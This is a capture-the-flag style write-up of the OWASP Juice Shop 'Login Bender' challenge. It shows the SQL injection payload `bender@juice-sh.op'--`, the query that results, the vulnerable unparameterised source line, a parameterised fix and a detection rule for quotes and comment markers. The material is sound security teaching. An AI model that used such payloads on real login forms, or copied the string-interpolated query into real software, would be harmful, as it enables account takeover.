# Login Bender

| Category | Difficulty | OWASP Top 10 (2021) | CWE | CVSS 3.1 |
|---|---|---|---|---|
| Injection (SQLi) | ⭐⭐⭐ | A03 Injection | [CWE-89](https://cwe.mitre.org/data/definitions/89.html) | 9.8 Critical · `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |

> **TL;DR:** Same SQL injection as [Login Admin](login-admin.md) / [Login Jim](login-jim.md), targeting Bender. `bender@juice-sh.op'--` in the email field logs you in as Bender without his password.

> Part of the **SQLi login set**: [Login Admin](login-admin.md) · [Login Jim](login-jim.md) · **Login Bender**. Same vulnerability, three targets.

## My approach

Identical technique to Login Jim — I named Bender by email and commented out the password check:

```
bender@juice-sh.op'--
```

Bender behaved **exactly the same as Jim**. Worth noting *why*: `' OR 1=1 --` would **not** get you Bender, because that returns every user and the app logs you in as the **first** row (admin). To land on a specific non-first user, you must pin the result with the email — which is the whole point this challenge drives home.

## Exploit

Email field:

```
bender@juice-sh.op'--
```

Resulting query:

```sql
SELECT * FROM Users WHERE email = 'bender@juice-sh.op'--' AND password = '...' AND deletedAt IS NULL
```

- `'` closes the string after Bender's email.
- `--` comments out the password and `deletedAt` checks.
- The query returns only Bender's row → authenticated as **Bender**, no password needed.

## Root cause (confirmed in source)

Exactly the same vulnerable line as the other two login challenges — the email is interpolated straight into the SQL string:

[`routes/login.ts#L34`](https://github.com/juice-shop/juice-shop/blob/3869057efb96c296a5ede7999c6f522b4c2075fa/routes/login.ts#L34)

```ts
models.sequelize.query(
  `SELECT * FROM Users WHERE email = '${req.body.email || ''}' AND password = '${security.hash(req.body.password || '')}' AND deletedAt IS NULL`,
  { model: UserModel, plain: true }
) // vuln-line loginAdminChallenge loginBenderChallenge loginJimChallenge
```

One unparameterised query is the root cause of **all three** login challenges — proof that a single injection point lets you authenticate as *anyone*, admin or ordinary customer.

## Fix

Parameterise the query (see [Login Admin](login-admin.md) for the full version):

```ts
models.sequelize.query(
  'SELECT * FROM Users WHERE email = ? AND password = ? AND deletedAt IS NULL',
  { replacements: [email, hashedPassword], model: UserModel, plain: true }
)
```

With bound parameters, `bender@juice-sh.op'--` is just a literal email that matches nothing, and login fails safely.

## Detection

Same as the set: alert on login emails containing `'`, `--` or `OR`. The real remediation is parameterisation, which removes the class entirely.
